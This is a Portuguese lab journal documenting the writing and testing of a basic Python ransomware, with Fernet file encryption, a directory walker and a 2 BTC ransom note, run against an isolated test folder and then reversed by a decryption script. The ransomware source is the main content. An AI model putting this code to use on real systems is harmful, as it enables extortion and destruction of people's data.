## [03/12 - 16:21] - Criando ambiente de testes
- Pasta 'test_files' criada com os arquivos 'senhas.txt' e 'topsecrets.txt' para simular informações do alvo
- Sendo criado em uma pasta separada para garantir isolamento

## [03/12 - 22:00] - Criando o script
- Bibliotecas usadas: cryptography.fernet
- Parte 1: Funções

* Gera a chave de criptografia
```python
def gen_key():
 chave = Fernet.generate_key()
 with open("chave.key", "wb") as key_file:
    key_file.write(chave)
```

* Carrega a chave salva
```python
def load_key():
   return open("chave.key", "rb").read()
```

* Criptografa um único arquivo
```python
def encrypt_file(arquivo, chave):
  f = Fernet(chave)
  with open(arquivo, "rb") as file:
      data = file.read()
  encrypted_data = f.encrypt(data)
  with open(arquivo, "wb") as file:
      file.write(encrypted_data)
```

* Encontra arquivos para criptografar
```python
def find_file(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswitch(".key"):
                lista.append(caminho)
    return lista

```

* mostra mensagem de resgate
```python
def create_msg():
    with open("READ THIS.txt", "w") as f:
        f.write("Seus arquivos foram criptografados\n")
        f.write("Envie 2 BTC para o endereço X e envie o comprovante\n")
        f.write("Após a confirmação do pagamento, você receberá a chave
```
- Part 2: Execução principal
```python
def main():
    gen_key()
    chave = load_key()
    arquivos = find_file("test_files")
    for arquivo in arquivos:
        encrypt_file(arquivo, chave)
    create_msg()
    print("Ransoware executado")

if __name__=="__main__":
    main()
```

## [04/12 - 14:35] - Rodando os testes
Depois de ajustes no código e instalação do pacote `cryptography`, o script executou com sucesso, criptografando ambos os arquivos `.txt` na pasta `test_files`.

**senhas.txt** — antes do script:
```
senha1: Salamaleykum_3503
senha2: Estoycomfome270103@
```

**senhas.txt** — após o script:
```
gAAAAABrEvwU1kKfUx7ZUGKErz0qTHgH14kqn0AZ9AD33z9GLEK_dyEpE1_iKChcANG2abC0QGJN7Dta1-M0YTV8Dk4ANVXb2g7A_XnWmzYaA5nsPHSnEDp5tDQhmZU1UI6BZmb3-w9q-OpD5uVmnurycB5Sxq9wVw==
```

**topsecrets.txt** — antes do script
```
Jucelino Wolfgang Asmodeus
168.054.973-33
```

**topsecrets.txt** — após do script
```
gAAAAABrEvwU6QKwGfScjcw4oJkQmrToBL0uifyer-whpQwiSpRj6nBlAeB1ITak-ylJMSNU_Qv7Y8FrvAnZzOdXgJB6vLGiUzW9nCSS8hhjkI9YYCX4reM1lBEr79Q1PtaYNMF-XJ7H
```
## [04/12 - 15:09] - Revertendo a criptografia

Usando a `chave.key` gerada no passo anterior, foi criado um novo script `descriptografar.py` para reverter o processo e restaurar o dados nos arquivos `senhas.txt` e `topsecrets.txt`

```python
from cryptography.fernet import Fernet
import os

def load_key():
    return open("chave.key", "rb").read()

def descript_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        data = file.read()
    decrypted_data = f.decrypt(data)
    with open(arquivo, "wb") as file:
        file.write(decrypted_data)

def find_file(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = load_key()
    arquivos = find_file("test_files")
    for arquivo in arquivos:
        descript_arquivo(arquivo, chave)
    print("Arquivos descriptografados com sucesso")

if __name__=="__main__":
    main()

```

EM sua grande maioria são apenas funções reaproveitadas do `ransoware.py`, a única nova função é `descript_arquivo` que realmente faz a descriptografação dos arquivos na pasta `test_files`

Como esperado, os arquivos da pasta `test_files` foram revertidos ao seus estados originais com sucesso e sem nenhum problema no código ou bibliotecas
